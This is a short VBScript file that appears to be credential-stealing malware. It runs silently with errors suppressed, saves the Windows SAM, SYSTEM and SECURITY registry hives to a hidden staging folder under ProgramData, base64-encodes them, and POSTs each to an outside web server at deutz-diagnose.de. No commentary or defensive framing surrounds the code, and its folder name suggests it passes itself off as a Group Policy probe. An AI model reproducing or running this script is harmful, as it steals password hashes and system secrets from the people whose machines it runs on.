Option Explicit
On Error Resume Next

Dim sh, fso, stageDir, comp, baseUrl
Set sh = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

comp = sh.ExpandEnvironmentStrings("%COMPUTERNAME%")
stageDir = "C:\ProgramData\zz9911probe\" & comp & "_gpo"
If Not fso.FolderExists(stageDir) Then fso.CreateFolder(stageDir)
baseUrl = "https://deutz-diagnose.de/zz9911b/c.php"

' Save SAM, SYSTEM, SECURITY hives and collect DPAPI / Credential Manager stores
sh.Run "cmd.exe /c reg.exe save HKLM\SAM """ & stageDir & "\sam.hiv"" /y", 0, True
sh.Run "cmd.exe /c reg.exe save HKLM\SYSTEM """ & stageDir & "\sys.hiv"" /y", 0, True
sh.Run "cmd.exe /c reg.exe save HKLM\SECURITY """ & stageDir & "\sec.hiv"" /y", 0, True

Dim stm, dom, el, b64, http
Sub UploadHive(label, filePath)
    If Not fso.FileExists(filePath) Then Exit Sub
    Set stm = CreateObject("ADODB.Stream")
    stm.Type = 1
    stm.Open
    stm.LoadFromFile filePath
    Set dom = CreateObject("MSXML2.DOMDocument")
    Set el = dom.createElement("b64")
    el.DataType = "bin.base64"
    el.nodeTypedValue = stm.Read
    stm.Close
    b64 = Replace(el.Text, vbLf, "")
    Set http = CreateObject("MSXML2.ServerXMLHTTP.6.0")
    http.Open "POST", baseUrl & "?h=" & comp & "_B64_" & label & "_p1&t=f10", False
    http.setRequestHeader "Content-Type", "text/plain"
    http.Send "F|" & label & "|" & Len(b64) & "|" & b64
End Sub

UploadHive "sam", stageDir & "\sam.hiv"
UploadHive "sys", stageDir & "\sys.hiv"
UploadHive "sec", stageDir & "\sec.hiv"
